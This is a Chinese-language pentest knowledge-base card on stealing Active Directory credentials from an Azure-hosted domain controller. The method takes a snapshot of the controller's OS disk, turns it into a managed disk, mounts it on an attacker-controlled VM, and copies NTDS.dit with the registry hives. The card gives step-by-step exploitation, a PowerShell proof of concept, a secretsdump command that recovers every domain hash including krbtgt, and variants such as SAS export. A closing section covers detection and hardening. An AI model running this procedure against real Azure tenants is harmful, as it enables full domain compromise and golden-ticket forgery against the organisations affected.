---
id: cloud-azure-dc-osdisk-snapshot-secretsdump-ntds
title: Azure 域控磁盘快照离线提取 NTDS 哈希：快照→托管磁盘→挂载受控 VM→secretsdump 解出域账号与 krbtgt 哈希
type: scenario
domain: cloud
path: cloud
technique: azure-dc-osdisk-snapshot-offline-ntds-credential-extraction
tags:
- cloud
- azure
- snapshot
- managed-disk
- ntds
- secretsdump
- credential-access
- active-directory
- post-exploitation
- powershell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: verifier-V1236
  verified_at: '2026-12-14T09:08:01+08:00'
  notes: 已对照原文与全部13张图核对：门户快照→托管磁盘→挂载数据盘流程（图01-05）、Az PowerShell 命令（Connect-AzAccount、Get-AzResourceGroup/Get-AzVm、New-AzSnapshotConfig/New-AzSnapshot、Get-AzSnapshot、New-AzDiskConfig/New-AzDisk，图07-12）与图13 门户磁盘验证均与卡片一致；图06 secretsdump LOCAL 输出（域账号 lmhash:nthash、krbtgt Kerberos 密钥、LSA secrets）与卡内命令 -system/-security/-ntds LOCAL 一致。原文未标产品版本（Azure 平台功能），未设 affected_versions。未验证点：未在 Azure 环境复测；CMK 加密边界为卡片补充说明，原文未涉及。
url: /docs/cloud/cloud-azure-dc-osdisk-snapshot-secretsdump-ntds/
draft: false
kb_aliases:
- Azure 快照窃取域控哈希
- Azure 域控磁盘快照
- NTDS.dit 离线提取
- Azure 磁盘挂载取哈希
- secretsdump Azure
- CloudCopy Azure 版
---

## 一句话结论

拥有 Azure 订阅/资源组内虚拟机与磁盘操作权限的账号，可以不对域控制器做任何登录或主机交互：直接对 DC 的 OS 磁盘创建快照，把快照还原成托管磁盘并挂到受控 VM，再从卷上复制 `NTDS.dit` 与 `SYSTEM`/`SECURITY` 注册表文件，用 secretsdump 离线解出全部域账号 NT 哈希、Kerberos 密钥（含 krbtgt）与 LSA secrets，完成对整个 AD 域的凭据接管。

## 原理

- **控制面权限等价于数据面访问**：Azure 托管磁盘快照（`Microsoft.Compute/snapshots`）是块级只读副本，创建快照走控制面 API，不需要 DC 的 guest 凭据、不需要远程登录、也不在 DC 上执行任何代码；因此主机侧 EDR、登录审计和常规横向检测都看不到这一步。
- **快照→磁盘→挂载的还原链**：用快照 `CreateOption Copy` 创建新的托管磁盘，再把磁盘作为数据盘挂到攻击者控制的 VM。Azure 托管磁盘默认启用平台托管密钥的静态加密（SSE），在同一平台内挂载时由 Azure 透明解密，VM 内看到的就是普通 NTFS 卷，可直接按文件复制。
- **所需文件都在系统盘上**：AD 数据库位于 `C:\Windows\NTDS\NTDS.dit`；解密它需要注册表 `SYSTEM`（boot key，用于解 PEK）与 `SECURITY`（LSA secrets、DPAPI machine key 等）。三者都在 DC 的系统盘上，所以只对一个 OS 磁盘做快照就足够，无需数据盘。
- **离线解析原理**：secretsdump 的 `LOCAL` 模式用 `SYSTEM` 解出 boot key，再用 boot key 解 `NTDS.dit` 中 PEK，进而解出每个域账号的 LM/NT 哈希与 Kerberos 密钥；`SECURITY` 提供 LSA secrets 与服务账号材料。拿到 `krbtgt` 哈希即可伪造黄金票据，等价于域控失陷。
- **为什么这是高价值手法**：整个过程只依赖 Azure RBAC 权限（如 Contributor/Owner 或自定义角色中的 `snapshots/write`、`disks/write`、`virtualMachines/write`），绕过了"必须在 DC 上执行代码"这一传统前提，把云平台管理面权限直接转换为域内最高凭据。

## 触发条件

- 持有可访问目标 DC 所在订阅/资源组的 Azure 账号，且角色允许创建快照、创建磁盘、创建/修改 VM（Contributor、Owner 或包含 `Microsoft.Compute/snapshots/write`、`Microsoft.Compute/disks/write`、`Microsoft.Compute/virtualMachines/write` 的自定义角色）。
- 目标 DC 是 Azure VM 且系统盘为托管磁盘（Azure 默认）。
- 能在快照/磁盘所在区域创建或控制一台 VM 用于挂载数据盘。
- 边界：若磁盘使用客户托管密钥（CMK）加密，还需要能访问对应 Key Vault 解包密钥；平台托管密钥场景下挂载即透明解密。原文未涉及 CMK，实际环境需先确认加密方式。

## 利用步骤

1. 定位目标：`Get-AzResourceGroup` 列出资源组，`Get-AzVm -ResourceGroupName <rg> -Name <dc>` 确认 DC 及其 OS 磁盘 `StorageProfile.OsDisk.ManagedDisk.Id`，记录区域。
2. 创建快照：用 `New-AzSnapshotConfig -SourceUri <OsDisk.Id> -Location <region> -CreateOption Copy` 生成配置，再 `New-AzSnapshot` 创建快照（门户亦可：DC 磁盘页 → Create snapshot）。
3. 快照转磁盘：`Get-AzSnapshot` 取快照对象，`New-AzDiskConfig -AccountType <sku> -Location <region> -CreateOption Copy -SourceResourceId <snapshot.Id>` 生成配置，`New-AzDisk` 创建磁盘；注意磁盘与快照必须在同一区域。
4. 挂载到受控 VM：把新磁盘作为数据盘附加到攻击者控制的 VM（新建 VM 时在 Disks 页添加，或对已有 VM 附加），登录该 VM 后磁盘以普通卷出现。
5. 复制取证文件：从挂载卷取 `Windows\NTDS\NTDS.dit`、`Windows\System32\config\SYSTEM`、`Windows\System32\config\SECURITY`（必要时加 `SAM`），传到装有 Impacket 的分析机。
6. 离线导出：`secretsdump.py -system SYSTEM -security SECURITY -ntds ntds.dit LOCAL`，输出域账号 `lmhash:nthash`、Kerberos 密钥（含 krbtgt）与 LSA secrets；之后可做 PtH、离线爆破或黄金票据。

## PoC

```powershell
Import-Module Az.Compute
Connect-AzAccount

$rg = '<resource-group>'; $location = '<region>'; $vmName = '<dc-vm>'
$vm = Get-AzVm -ResourceGroupName $rg -Name $vmName

$snapCfg = New-AzSnapshotConfig -SourceUri $vm.StorageProfile.OsDisk.ManagedDisk.Id `
    -Location $location -CreateOption Copy
$snap = New-AzSnapshot -Snapshot $snapCfg -SnapshotName 'snapwithhashes' -ResourceGroupName $rg

$diskCfg = New-AzDiskConfig -AccountType Premium_LRS -Location $location `
    -CreateOption Copy -SourceResourceId $snap.Id
New-AzDisk -Disk $diskCfg -ResourceGroupName $rg -DiskName 'HashesDisk'
# 将 HashesDisk 作为数据盘附加到受控 VM，复制 SYSTEM/SECURITY/NTDS.dit 后：
```

```bash
./secretsdump.py -system SYSTEM -security SECURITY -ntds ntds.dit LOCAL
# -> 域账号 lmhash:nthash、kerberos keys（含 krbtgt）、LSA secrets
```

## 变体与关联

- 云厂商对应手法：AWS 的公开 EBS 快照挂载挖凭据、CloudCopy 直接对 DC 卷做快照；Azure 本卡是同一"云磁盘快照离线取哈希"思路的托管磁盘版本。
- 变体：对快照生成 SAS URL 导出到攻击者存储后异地分析；对备份保管库/恢复服务中的 DC 备份做同样提取；若已有同订阅 VM，可跳过新建 VM 直接附加磁盘。
- 关联：[[cloud-public-ebs-snapshot-volume-mount-credential-loot]]（AWS 公开快照→挂卷挖 AK/SK）；[[cloud-public-rds-snapshot-restore-master-password-data-loot]]（快照还原改密码取数）；域内离线解析细节见 `pentest/ad` 下 NTDS.dit 导出与 secretsdump 相关卡。
- 边界：该手法要求控制面写权限；只有 VM 读权限（Reader）或仅能连接 VM 但无快照/磁盘权限时不可用。

## 检测与防御

- 检测：Azure Activity Log 重点监控 `Microsoft.Compute/snapshots/write`、`Microsoft.Compute/disks/write`、`Microsoft.Compute/virtualMachines/write`（尤其向 VM 附加数据盘）、快照/磁盘导出与 SAS 生成；对域控资源组出现任何快照或磁盘创建即告警。
- 防御：对域控所在资源组实施最小权限 RBAC，快照/磁盘操作仅限受控运维身份；用 Azure Policy 禁止或限制在 DC 资源组创建快照/磁盘；所有账号启用 MFA；对 DC 磁盘使用客户托管密钥并隔离 Key Vault 权限。
- 加固认知：授予 `Microsoft.Compute/snapshots/write` 等于授予"读取该磁盘全部内容"，对 DC 而言等价于域控哈希泄露；应把该权限视为 Tier-0 权限管理。
- 响应：发现异常快照后立即删除、轮换域内高权限账号与 krbtgt（两次）密码，并排查是否已生成黄金票据。
